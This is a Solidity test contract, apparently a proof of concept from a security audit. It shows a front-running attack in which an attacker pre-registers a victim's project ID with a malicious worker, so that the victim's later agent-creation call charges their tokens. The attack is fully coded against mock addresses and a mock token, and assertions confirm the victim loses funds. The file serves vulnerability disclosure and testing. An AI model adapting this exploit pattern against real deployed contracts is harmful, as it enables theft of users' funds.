// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_447_L06_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xA11CE);
    address internal constant MALICIOUS_WORKER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 pid = keccak256("victim-project-collision");
        string memory proposal = "base64-proposal";
        string memory serverURL = "https://server.example";

        vm.prank(ATTACKER);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, MALICIOUS_WORKER, serverURL
        );

        uint256 beforeBal = mockToken.balanceOf(VICTIM);

        vm.prank(VICTIM);
        (bool ok,) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithToken,
                (pid, proposal, LEGIT_WORKER, serverURL, address(mockToken))
            )
        );

        assertTrue(ok, "victim call reverted; no payment collision occurred");

        uint256 afterBal = mockToken.balanceOf(VICTIM);
        assertLt(afterBal, beforeBal, "victim did not lose funds to poisoned request");
    }
}
